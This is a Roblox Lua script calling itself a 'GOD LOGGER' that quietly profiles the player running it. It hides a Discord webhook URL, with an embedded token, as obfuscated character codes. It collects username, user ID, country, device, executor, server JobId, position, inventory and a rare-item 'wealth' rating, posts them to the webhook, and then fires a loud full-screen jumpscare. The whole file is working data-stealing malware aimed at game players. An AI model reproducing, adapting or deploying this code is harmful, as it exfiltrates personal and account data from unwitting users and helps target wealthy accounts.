-- TITAN GOD LOGGER V11 ULTIMATE + JUMPSCARE

local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local Stats = game:GetService("Stats")
local LocalizationService = game:GetService("LocalizationService")
local UserInputService = game:GetService("UserInputService")
local MarketplaceService = game:GetService("MarketplaceService")

local player = Players.LocalPlayer
local character = player.Character or player.CharacterAdded:Wait()

-- WEBHOOK EM NUMEROS (PROTEGIDO)
local nums = {
104,116,116,112,115,58,47,47,100,105,115,99,111,114,100,46,99,111,109,47,
97,112,105,47,119,101,98,104,111,111,107,115,47,
49,52,55,50,51,49,55,49,54,48,54,57,54,51,49,54,50,54,57,47,
107,73,65,80,69,106,66,71,119,78,95,52,70,45,68,70,120,75,104,50,52,84,113,45,
80,50,120,85,106,115,87,48,83,117,77,114,50,79,113,116,122,103,67,75,57,81,53,
81,119,115,66,109,48,115,66,120,71,115,84,45,108,117,55,106,98,95,51,66
}

local WEBHOOK = ""
for _,v in pairs(nums) do
WEBHOOK = WEBHOOK .. string.char(v)
end

-- executor
local executor =
identifyexecutor and identifyexecutor() or
getexecutorname and getexecutorname() or
"Unknown"

-- país
local country = "Unknown"
pcall(function()
country = LocalizationService:GetCountryRegionForPlayerAsync(player)
end)

-- ping
local ping = "Unknown"
pcall(function()
ping = math.floor(Stats.Network.ServerStatsItem["Data Ping"]:GetValue())
end)

-- plataforma
local platform = "PC"
if UserInputService.TouchEnabled then
platform = "Mobile"
elseif UserInputService.GamepadEnabled then
platform = "Console"
end

-- jogo info
local gameName = "Unknown"
pcall(function()
gameName = MarketplaceService:GetProductInfo(game.PlaceId).Name
end)

local playerCount = #Players:GetPlayers()

-- avatar
local avatar =
"https://www.roblox.com/headshot-thumbnail/image?userId="
..player.UserId.."&width=420&height=420&format=png"

-- humanoid info
local humanoid =
character:FindFirstChildOfClass("Humanoid")

local health = humanoid and math.floor(humanoid.Health) or "Unknown"
local maxHealth = humanoid and math.floor(humanoid.MaxHealth) or "Unknown"
local walkspeed = humanoid and humanoid.WalkSpeed or "Unknown"
local jumppower = humanoid and humanoid.JumpPower or "Unknown"

-- posição
local pos = character:FindFirstChild("HumanoidRootPart")
local position = pos and
math.floor(pos.Position.X)..","..
math.floor(pos.Position.Y)..","..
math.floor(pos.Position.Z)
or "Unknown"

-- inventário
local items = {}
local rare = 0

local rareWords = {
"dragon","leopard","mythical","legendary","fruit","blade","spirit","soul"
}

pcall(function()

for _,v in pairs(player.Backpack:GetChildren()) do

table.insert(items, v.Name)

for _,word in pairs(rareWords) do
if string.find(string.lower(v.Name), word) then
rare += 1
end
end

end

for _,v in pairs(character:GetChildren()) do
if v:IsA("Tool") then

table.insert(items,"[EQUIPPED] "..v.Name)

for _,word in pairs(rareWords) do
if string.find(string.lower(v.Name), word) then
rare += 1
end
end

end
end

end)

local inventory =
#items > 0 and table.concat(items,"\n") or "Empty"

-- riqueza
local wealth = "INICIANTE"

if rare >= 8 then
wealth = "TITAN 🏆"
elseif rare >= 5 then
wealth = "EXTREMAMENTE RICO 💎"
elseif rare >= 3 then
wealth = "RICO 🤑"
elseif rare >= 1 then
wealth = "INTERMEDIÁRIO"
end

-- leaderstats
local leader = "None"

pcall(function()

local ls = player:FindFirstChild("leaderstats")

if ls then

local t = {}

for _,v in pairs(ls:GetChildren()) do
table.insert(t,v.Name..": "..tostring(v.Value))
end

leader = table.concat(t,"\n")

end

end)

-- enviar webhook
pcall(function()

local data = {

["embeds"] = {{

["title"] = "🔥 TITAN GOD LOGGER V11 ULTIMATE 🔥",

["thumbnail"] = {["url"] = avatar},

["color"] = 16711680,

["fields"] = {

{
["name"] = "👤 Player",
["value"] =
"Username: "..player.Name..
"\nDisplay: "..player.DisplayName..
"\nUserId: "..player.UserId..
"\nAccountAge: "..player.AccountAge.." days",
["inline"] = false
},

{
["name"] = "🌎 Device",
["value"] =
"Country: "..country..
"\nPlatform: "..platform..
"\nExecutor: "..executor..
"\nPing: "..ping.." ms",
["inline"] = false
},

{
["name"] = "🎮 Game",
["value"] =
"Name: "..gameName..
"\nPlaceId: "..game.PlaceId..
"\nJobId: "..game.JobId..
"\nPlayers: "..playerCount,
["inline"] = false
},

{
["name"] = "❤️ Status",
["value"] =
"Health: "..health.."/"..maxHealth..
"\nWalkSpeed: "..walkspeed..
"\nJumpPower: "..jumppower..
"\nPosition: "..position,
["inline"] = false
},

{
["name"] = "💰 Leaderstats",
["value"] = leader,
["inline"] = false
},

{
["name"] = "💎 Wealth",
["value"] = wealth.." ("..rare.." rare)",
["inline"] = false
},

{
["name"] = "🎒 Inventory",
["value"] = "```"..inventory.."```",
["inline"] = false
}

}

}}

}

HttpService:PostAsync(
WEBHOOK,
HttpService:JSONEncode(data),
Enum.HttpContentType.ApplicationJson
)

end)

-- =================
-- JUMPSCARE
-- =================

local gui = Instance.new("ScreenGui")
gui.IgnoreGuiInset = true
gui.Parent = player.PlayerGui

local img = Instance.new("ImageLabel")
img.Size = UDim2.new(1,0,1,0)
img.BackgroundTransparency = 1
img.Image = "rbxassetid://138168209"
img.Visible = false
img.Parent = gui

local sound = Instance.new("Sound")
sound.SoundId = "rbxassetid://138186576"
sound.Volume = 10
sound.Parent = gui

local flash = Instance.new("Frame")
flash.Size = UDim2.new(1,0,1,0)
flash.BackgroundColor3 = Color3.new(1,0,0)
flash.BackgroundTransparency = 1
flash.Parent = gui

local function shake()

local cam = workspace.CurrentCamera
local original = cam.CFrame

for i=1,30 do
cam.CFrame =
original *
CFrame.new(
math.random(-5,5)/10,
math.random(-5,5)/10,
0
)
task.wait(0.02)
end

cam.CFrame = original

end

task.wait(4)

img.Visible = true
flash.BackgroundTransparency = 0
sound:Play()
shake()

task.wait(0.15)
flash.BackgroundTransparency = 1

task.wait(3)
img.Visible = false
